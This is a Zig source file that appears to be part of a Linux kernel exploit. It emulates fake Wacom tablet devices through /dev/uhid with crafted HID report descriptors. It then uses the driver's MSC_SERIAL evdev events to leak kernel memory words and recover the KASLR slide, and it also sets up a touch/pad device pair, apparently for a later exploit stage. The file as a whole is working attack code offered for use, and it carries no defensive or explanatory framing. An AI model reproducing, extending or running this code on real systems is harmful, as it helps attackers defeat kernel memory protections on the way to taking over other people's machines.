const std = @import("std");
const sys = @import("sys.zig");
const config = @import("config.zig");

const UHID_DESTROY: u32 = 1;
const UHID_START: u32 = 2;
const UHID_GET_REPORT: u32 = 9;
const UHID_GET_REPORT_REPLY: u32 = 10;
const UHID_CREATE2: u32 = 11;
const UHID_INPUT2: u32 = 12;
const UHID_SET_REPORT: u32 = 13;
const UHID_SET_REPORT_REPLY: u32 = 14;

const BUS_USB: u16 = 0x03;
const WACOM_VID: u32 = 0x056a;
const UHID_EVENT_SIZE: usize = 4380;

fn wr16(b: []u8, o: usize, v: u16) void {
    std.mem.writeInt(u16, b[o..][0..2], v, .little);
}

fn wr32(b: []u8, o: usize, v: u32) void {
    std.mem.writeInt(u32, b[o..][0..4], v, .little);
}

fn rd32(b: []const u8, o: usize) u32 {
    return std.mem.readInt(u32, b[o..][0..4], .little);
}

fn copyZ(dst: []u8, src: []const u8) void {
    const n = @min(src.len, dst.len - 1);
    @memcpy(dst[0..n], src[0..n]);
    dst[n] = 0;
}

pub const InputEvent = extern struct {
    sec: i64,
    usec: i64,
    type: u16,
    code: u16,
    value: i32,
};

comptime {
    if (@sizeOf(InputEvent) != 24) @compileError("unexpected input_event size");
}

const EV_MSC: u16 = 0x04;
const MSC_SERIAL: u16 = 0x00;

const NAME_TOUCH = "wacom-pair-touch";
const NAME_PAD = "wacom-pair-pad";
const NAME_ANCHOR = "wacom-anchor";
const PHYS_COMMON = "uhidpair/99";

const rdesc_touch = [_]u8{
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00, 0x09, 0x42,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01,
    0x81, 0x02, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
    0x75, 0x01, 0x95, 0x01, 0x81, 0x02, 0x05, 0x01,
    0x09, 0x30, 0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02, 0x09, 0x31,
    0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81,
    0x02, 0xc0, 0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09, 0x15, 0x00,
    0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0,
};

const rdesc_pad = [_]u8{
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02, 0x05, 0x0d,
    0x09, 0x39, 0xa1, 0x00, 0x06, 0x0d, 0xff, 0x0a,
    0x86, 0x09, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01,
    0x95, 0x01, 0x81, 0x02, 0x06, 0x0d, 0xff, 0x0a,
    0x54, 0x04, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01,
    0x95, 0x01, 0x81, 0x02, 0xc0, 0xc0, 0xc0,
};

const rdesc_tpl = [_]u8{
    0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
    0x85, 0x01, 0x05, 0x0d, 0x09, 0x32,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x08,
    0x95, 0x01, 0x81, 0x02, 0x05, 0x0d,
    0x1a, 0x00, 0x01, 0x2a, 0x00, 0x00,
    0x09, 0x5b, 0x15, 0x00, 0x27, 0xff,
    0xff, 0xff, 0x7f, 0x75, 0x20, 0x95,
    0x01, 0x81, 0x02, 0xc0, 0xc0,
};

pub fn openUhid() c_int {
    const fd = sys.c.open("/dev/uhid", sys.O_RDWR | sys.O_CLOEXEC | sys.O_NONBLOCK, 0);
    if (fd < 0) sys.log("[-] open /dev/uhid errno={d}\n", .{sys.errno()});
    return fd;
}

pub fn uhidCreate(fd: c_int, name: []const u8, phys: []const u8, pid: u32, rdesc: []const u8) bool {
    var ev: [UHID_EVENT_SIZE]u8 = @splat(0);
    wr32(&ev, 0, UHID_CREATE2);
    copyZ(ev[4..132], name);
    if (phys.len != 0) copyZ(ev[132..196], phys);
    copyZ(ev[196..260], name);
    const rn = @min(rdesc.len, 4096);
    @memcpy(ev[280 .. 280 + rn], rdesc[0..rn]);
    wr16(&ev, 260, @intCast(rn));
    wr16(&ev, 262, BUS_USB);
    wr32(&ev, 264, WACOM_VID);
    wr32(&ev, 268, pid);
    const w = sys.c.write(fd, &ev, UHID_EVENT_SIZE);
    if (w != UHID_EVENT_SIZE) {
        sys.log("[-] UHID_CREATE2 errno={d}\n", .{sys.errno()});
        return false;
    }
    return true;
}

pub fn uhidDestroy(fd: c_int) void {
    var ev: [UHID_EVENT_SIZE]u8 = @splat(0);
    wr32(&ev, 0, UHID_DESTROY);
    _ = sys.c.write(fd, &ev, UHID_EVENT_SIZE);
}

fn uhidInput2(fd: c_int, payload: ?[]const u8, inrange: bool) bool {
    var ev: [UHID_EVENT_SIZE]u8 = @splat(0);
    wr32(&ev, 0, UHID_INPUT2);
    wr16(&ev, 4, 6);
    if (payload) |p| {
        const n = @min(p.len, 4096);
        @memcpy(ev[6 .. 6 + n], p[0..n]);
    }
    ev[6] = 0x01;
    ev[7] = if (inrange) 1 else 0;
    return sys.c.write(fd, &ev, UHID_EVENT_SIZE) == UHID_EVENT_SIZE;
}

pub fn uhidInputRaw(fd: c_int, data: []const u8) bool {
    var ev: [UHID_EVENT_SIZE]u8 = @splat(0);
    wr32(&ev, 0, UHID_INPUT2);
    const n = @min(data.len, 4096);
    wr16(&ev, 4, @intCast(n));
    @memcpy(ev[6 .. 6 + n], data[0..n]);
    return sys.c.write(fd, &ev, UHID_EVENT_SIZE) == UHID_EVENT_SIZE;
}

fn replyIfNeeded(fd: c_int, ev: *const [UHID_EVENT_SIZE]u8) void {
    const t = rd32(ev, 0);
    if (t == UHID_GET_REPORT) {
        var rep: [UHID_EVENT_SIZE]u8 = @splat(0);
        wr32(&rep, 0, UHID_GET_REPORT_REPLY);
        wr32(&rep, 4, rd32(ev, 4));
        _ = sys.c.write(fd, &rep, UHID_EVENT_SIZE);
    } else if (t == UHID_SET_REPORT) {
        var rep: [UHID_EVENT_SIZE]u8 = @splat(0);
        wr32(&rep, 0, UHID_SET_REPORT_REPLY);
        wr32(&rep, 4, rd32(ev, 4));
        _ = sys.c.write(fd, &rep, UHID_EVENT_SIZE);
    }
}

fn pumpUntilStart(fd: c_int, deadline_ms: i64) bool {
    var ev: [UHID_EVENT_SIZE]u8 = undefined;
    while (sys.nowMs() < deadline_ms) {
        const n = sys.c.read(fd, &ev, UHID_EVENT_SIZE);
        if (n < 0 and sys.errno() == sys.EAGAIN) {
            sys.sleepMs(5);
            continue;
        }
        if (n <= 0) continue;
        if (rd32(&ev, 0) == UHID_START) return true;
        replyIfNeeded(fd, &ev);
    }
    return false;
}

fn pumpDrain(fd: c_int, deadline_ms: i64) bool {
    var ev: [UHID_EVENT_SIZE]u8 = undefined;
    var idle: u32 = 0;
    while (sys.nowMs() < deadline_ms) {
        const n = sys.c.read(fd, &ev, UHID_EVENT_SIZE);
        if (n < 0 and sys.errno() == sys.EAGAIN) {
            idle += 1;
            if (idle >= 2) return true;
            sys.sleepMs(10);
            continue;
        }
        idle = 0;
        if (n <= 0) continue;
        replyIfNeeded(fd, &ev);
    }
    return false;
}

fn genRdesc(index: u32, out: *[64]u8) usize {
    @memcpy(out[0..rdesc_tpl.len], rdesc_tpl[0..]);
    const usage_max: u16 = @intCast(0x0100 + index - 1);
    var i: usize = 0;
    while (i + 4 < rdesc_tpl.len) : (i += 1) {
        if (out[i] == 0x2a and out[i + 3] == 0x09 and out[i + 4] == 0x5b) {
            out[i + 1] = @intCast(usage_max & 0xff);
            out[i + 2] = @intCast(usage_max >> 8);
            break;
        }
    }
    return rdesc_tpl.len;
}

pub const EventList = struct {
    names: [256][32]u8 = undefined,
    lens: [256]usize = @splat(0),
    n: usize = 0,

    pub fn get(self: *const EventList, i: usize) []const u8 {
        return self.names[i][0..self.lens[i]];
    }
};

fn listEvents(out: *EventList) usize {
    out.n = sys.listDirPrefix("/dev/input", "event", out.names[0..], out.lens[0..]);
    var tmp: EventList = undefined;
    const n2 = sys.listDirPrefix("/sys/class/input", "event", tmp.names[0..], tmp.lens[0..]);
    var i: usize = 0;
    while (i < n2 and out.n < out.names.len) : (i += 1) {
        const name = tmp.get(i);
        var seen = false;
        var j: usize = 0;
        while (j < out.n) : (j += 1) {
            if (std.mem.eql(u8, name, out.get(j))) {
                seen = true;
                break;
            }
        }
        if (!seen) {
            @memcpy(out.names[out.n][0..name.len], name);
            out.lens[out.n] = name.len;
            out.n += 1;
        }
    }
    return out.n;
}

fn pumpEvents(fd: c_int, started: *bool) void {
    var ev: [UHID_EVENT_SIZE]u8 = undefined;
    while (true) {
        const n = sys.c.read(fd, &ev, UHID_EVENT_SIZE);
        if (n <= 0) break;
        if (rd32(&ev, 0) == UHID_START) started.* = true;
        replyIfNeeded(fd, &ev);
    }
}

fn waitForAnchor(fd: c_int, old: *const EventList, out: *[64]u8, timeout_ms: i64, started: *bool) bool {
    var deadline = sys.nowMs() + timeout_ms;
    var extended = false;
    var cur: EventList = undefined;
    while (sys.nowMs() < deadline) {
        pumpEvents(fd, started);
        if (started.* and !extended) {
            extended = true;
            deadline = sys.nowMs() + 1000;
        }
        const n = listEvents(&cur);
        var i: usize = 0;
        while (i < n) : (i += 1) {
            const name = cur.get(i);
            var seen = false;
            var j: usize = 0;
            while (j < old.n) : (j += 1) {
                if (std.mem.eql(u8, name, old.get(j))) {
                    seen = true;
                    break;
                }
            }
            if (!seen) {
                _ = std.mem.printSentinel(out, "/dev/input/{s}", .{name}, 0) catch return false;
                return true;
            }
        }
        sys.sleepMs(10);
    }
    return false;
}

var anchor_diag_done: bool = false;

const diag_mouse_rdesc = [_]u8{
    0x05, 0x01, 0x09, 0x02, 0xa1, 0x01, 0x09, 0x01, 0xa1, 0x00,
    0x05, 0x09, 0x19, 0x01, 0x29, 0x03, 0x15, 0x00, 0x25, 0x01,
    0x95, 0x03, 0x75, 0x01, 0x81, 0x02, 0x95, 0x01, 0x75, 0x05,
    0x81, 0x01, 0x05, 0x01, 0x09, 0x30, 0x09, 0x31, 0x15, 0x81,
    0x25, 0x7f, 0x75, 0x08, 0x95, 0x02, 0x81, 0x06, 0xc0, 0xc0,
};

fn logHidBinding() void {
    const has_mouse = blk: {
        var old: EventList = undefined;
        _ = listEvents(&old);
        const fd = openUhid();
        if (fd < 0) break :blk false;
        defer _ = sys.c.close(fd);
        if (!uhidCreate(fd, "diag-mouse", "", 0x0002, &diag_mouse_rdesc)) break :blk false;
        var node_buf: [64]u8 = undefined;
        var started2 = false;
        const ok = waitForAnchor(fd, &old, &node_buf, 1200, &started2);
        if (!ok) uhidDestroy(fd);
        break :blk ok;
    };
    sys.log("[-] diag generic_mouse_evdev={d}\n", .{@as(u32, @intFromBool(has_mouse))});
}

fn diagAnchorFail(pid: u32, started: bool) void {
    if (anchor_diag_done) return;
    anchor_diag_done = true;
    sys.setErrno(0);
    const dfd = sys.c.open("/dev/input", sys.O_RDONLY | sys.O_DIRECTORY | sys.O_CLOEXEC, 0);
    const dir_errno: c_int = if (dfd < 0) sys.errno() else 0;
    if (dfd >= 0) _ = sys.c.close(dfd);
    var names: [64][32]u8 = undefined;
    var lens: [64]usize = @splat(0);
    const nd = sys.listDirPrefix("/dev/input", "event", names[0..], lens[0..]);
    const ns = sys.listDirPrefix("/sys/class/input", "event", names[0..], lens[0..]);
    const has_wacom = sys.c.access("/sys/bus/hid/drivers/wacom", 0) == 0;
    const has_hidgen = sys.c.access("/sys/bus/hid/drivers/hid-generic", 0) == 0;
    sys.log("[-] diag anchor pid=0x{x} started={d} dev_input_errno={d} dev_events={d} sys_events={d} wacom_drv={d} hid_generic={d}\n", .{
        pid,                               @as(u32, @intFromBool(started)),    dir_errno, nd, ns,
        @as(u32, @intFromBool(has_wacom)), @as(u32, @intFromBool(has_hidgen)),
    });
    const has_mouse = blk: {
        var old: EventList = undefined;
        _ = listEvents(&old);
        const fd = openUhid();
        if (fd < 0) break :blk false;
        defer _ = sys.c.close(fd);
        if (!uhidCreate(fd, "diag-mouse", "", 0x0002, &diag_mouse_rdesc)) break :blk false;
        var node_buf: [64]u8 = undefined;
        var started2 = false;
        const ok = waitForAnchor(fd, &old, &node_buf, 1200, &started2);
        if (!ok) uhidDestroy(fd);
        break :blk ok;
    };
    sys.log("[-] diag generic_mouse_evdev={d}\n", .{@as(u32, @intFromBool(has_mouse))});
}

fn readMscSerial(evfd: c_int, timeout_ms: i64) ?u32 {
    const deadline = sys.nowMs() + timeout_ms;
    var ev: InputEvent = undefined;
    while (sys.nowMs() < deadline) {
        const n = sys.c.read(evfd, @ptrCast(&ev), @sizeOf(InputEvent));
        if (n == @sizeOf(InputEvent)) {
            if (ev.type == EV_MSC and ev.code == MSC_SERIAL) return @bitCast(ev.value);
            continue;
        }
        sys.sleepMs(5);
    }
    return null;
}

fn leakRead(uhidfd: c_int, evfd: c_int, payload: ?[]const u8, inrange: bool) ?u32 {
    var ev: InputEvent = undefined;
    while (sys.c.read(evfd, @ptrCast(&ev), @sizeOf(InputEvent)) == @sizeOf(InputEvent)) {}
    if (!uhidInput2(uhidfd, payload, inrange)) return null;
    return readMscSerial(evfd, 500);
}

const Anchor = struct {
    fd: c_int = -1,
    evfd: c_int = -1,
    rdesc: [64]u8 = undefined,
    rlen: usize = 0,
    node: [64]u8 = undefined,
    node_len: usize = 0,
    name: [64]u8 = undefined,
    name_len: usize = 0,
    drv: [32]u8 = undefined,
    drv_len: usize = 0,
};

fn anchorIdentify(a: *Anchor) void {
    const node = a.node[0..a.node_len];
    const base = if (std.mem.lastIndexOfScalar(u8, node, '/')) |i| node[i + 1 ..] else node;
    var path_buf: [128]u8 = undefined;
    const p1 = std.mem.printSentinel(&path_buf, "/sys/class/input/{s}/device/name", .{base}, 0) catch return;
    if (sys.readFileInto(p1, &a.name)) |n| {
        a.name_len = std.mem.trimEnd(u8, a.name[0..n], "\r\n\x00").len;
    }
    var drv_path: [128]u8 = undefined;
    const p2 = std.mem.printSentinel(&drv_path, "/sys/class/input/{s}/device/device/driver", .{base}, 0) catch return;
    var n = sys.c.readlink(p2, &a.drv, a.drv.len);
    if (n < 0) {
        const p3 = std.mem.printSentinel(&drv_path, "/sys/class/input/{s}/device/driver", .{base}, 0) catch return;
        n = sys.c.readlink(p3, &a.drv, a.drv.len);
    }
    if (n > 0) {
        const raw = a.drv[0..@intCast(n)];
        const cut = std.mem.lastIndexOfScalar(u8, raw, '/') orelse 0;
        const part = if (cut > 0) raw[cut + 1 ..] else raw;
        @memcpy(a.drv[0..part.len], part);
        a.drv_len = part.len;
    }
}

var anchor_hard_fail = false;

fn anchorCreate(a: *Anchor, index: u32) bool {
    if (anchor_hard_fail) return false;
    a.rlen = genRdesc(index, &a.rdesc);
    const products = [_]u32{ 0x0001, 0x2200 + index, 0x0018 };
    var last_started = false;
    var last_pid: u32 = 0x2200 + index;
    for (products, 0..) |pid, pi| {
        var old: EventList = undefined;
        _ = listEvents(&old);
        a.fd = openUhid();
        if (a.fd < 0) return false;
        last_pid = pid;
        if (!uhidCreate(a.fd, NAME_ANCHOR, "", pid, a.rdesc[0..a.rlen])) {
            _ = sys.c.close(a.fd);
            a.fd = -1;
            continue;
        }
        var started = false;
        const timeout_ms: i64 = if (pi < 2) 1500 else 1000;
        if (!waitForAnchor(a.fd, &old, &a.node, timeout_ms, &started)) {
            last_started = started;
            if (pi == products.len - 1) logHidBinding();
            uhidDestroy(a.fd);
            _ = sys.c.close(a.fd);
            a.fd = -1;
            continue;
        }
        a.node_len = std.mem.indexOfScalar(u8, &a.node, 0) orelse a.node.len;
        const node_z: [*:0]const u8 = @ptrCast(&a.node);
        var open_try: usize = 0;
        while (open_try < 50) : (open_try += 1) {
            a.evfd = sys.c.open(node_z, sys.O_RDONLY | sys.O_NONBLOCK | sys.O_CLOEXEC, 0);
            if (a.evfd >= 0) break;
            if (sys.errno() != sys.ENOENT) break;
            sys.sleepMs(10);
        }
        if (a.evfd < 0) {
            sys.log("[-] open evdev {s} errno={d}\n", .{ a.node[0..a.node_len], sys.errno() });
            anchorClose(a);
            return false;
        }
        anchorIdentify(a);
        if (!started and !pumpUntilStart(a.fd, sys.nowMs() + 2000)) {
            sys.log("[-] anchor probe did not start (index {d})\n", .{index});
            anchorClose(a);
            return false;
        }
        _ = pumpDrain(a.fd, sys.nowMs() + 500);
        return true;
    }
    sys.log("[-] no evdev node for anchor index {d}\n", .{index});
    diagAnchorFail(last_pid, last_started);
    anchor_hard_fail = true;
    return false;
}

fn anchorClose(a: *Anchor) void {
    if (a.evfd >= 0) _ = sys.c.close(a.evfd);
    if (a.fd >= 0) {
        uhidDestroy(a.fd);
        _ = sys.c.close(a.fd);
    }
    a.fd = -1;
    a.evfd = -1;
}

var anchor_logged: bool = false;

fn leakWord(index: u32) ?u32 {
    var a = Anchor{};
    if (!anchorCreate(&a, index)) {
        anchorClose(&a);
        return null;
    }
    if (!anchor_logged) {
        anchor_logged = true;
        sys.log("[k] anchor node={s} name={s} driver={s} (idx={d})\n", .{
            a.node[0..a.node_len],
            if (a.name_len > 0) a.name[0..a.name_len] else "?",
            if (a.drv_len > 0) a.drv[0..a.drv_len] else "?",
            index,
        });
    }
    const v = leakRead(a.fd, a.evfd, null, true);
    anchorClose(&a);
    return v;
}

pub fn leakSlide(profile: *const config.Profile, slide_out: *u64) bool {
    if (profile.have_slide) {
        slide_out.* = profile.slide;
        sys.log("[+] slide (profile) = 0x{x}\n", .{profile.slide});
        return true;
    }
    if (profile.uhid.worker_link == 0 and profile.uhid.n_worker_link_alt == 0) {
        sys.log("[-] UHID leak: worker_link not configured\n", .{});
        return false;
    }
    const deltas = [_]i32{ 0, -2, 2, -4, 4 };
    for (deltas, 0..) |delta, ci| {
        const idx: i32 = @as(i32, @intCast(profile.uhid.kaslr_idx)) + delta;
        if (idx < 0) continue;
        var attempt: u32 = 0;
        while (attempt < 2) : (attempt += 1) {
            if (attempt != 0 or ci != 0) sys.sleepMs(200);
            const lo = leakWord(@intCast(idx)) orelse {
                sys.log("[k] idx={d} read=no\n", .{idx});
                continue;
            };
            const hi = leakWord(@intCast(idx + 1)) orelse {
                sys.log("[k] idx={d} read=no\n", .{idx});
                continue;
            };
            const w: u64 = (@as(u64, hi) << 32) | @as(u64, lo);
            var li: usize = 0;
            while (li <= profile.uhid.n_worker_link_alt) : (li += 1) {
                const link = if (li == 0) profile.uhid.worker_link else profile.uhid.worker_link_alt[li - 1];
                if (link == 0) continue;
                if (w < link) continue;
                const s = w - link;
                if ((s & 0x1fffff) == 0 and (w >> 48) == 0xffff) {
                    sys.log("[k] idx={d} w=0x{x} s=0x{x} ok link=0x{x}\n", .{ idx, w, s, link });
                    if (idx != profile.uhid.kaslr_idx) sys.log("[*] kaslr index adjusted {d} -> {d}\n", .{ profile.uhid.kaslr_idx, idx });
                    slide_out.* = s;
                    return true;
                }
            }
            sys.log("[k] idx={d} w=0x{x} s=0x{x} align-fail\n", .{ idx, w, w -% profile.uhid.worker_link });
        }
    }
    if (profile.uhid.kaslr_idx == 2288) {
        if (leakWord((4808 - 88) / 4)) |slo| {
            sys.log("[k] self.lo=0x{x} (expect low12=0x2c8)\n", .{slo});
        } else {
            sys.log("[k] self=unavailable\n", .{});
        }
    }
    return false;
}

pub fn makePair(fd_t: *c_int, fd_p: *c_int) bool {
    fd_t.* = openUhid();
    fd_p.* = openUhid();
    if (fd_t.* < 0 or fd_p.* < 0) return false;
    if (!uhidCreate(fd_t.*, NAME_TOUCH, PHYS_COMMON, 0x1101, &rdesc_touch)) return false;
    if (!uhidCreate(fd_p.*, NAME_PAD, PHYS_COMMON, 0x1102, &rdesc_pad)) return false;
    const t0 = sys.nowMs();
    _ = pumpUntilStart(fd_t.*, t0 + 1500);
    _ = pumpUntilStart(fd_p.*, t0 + 1500);
    return true;
}
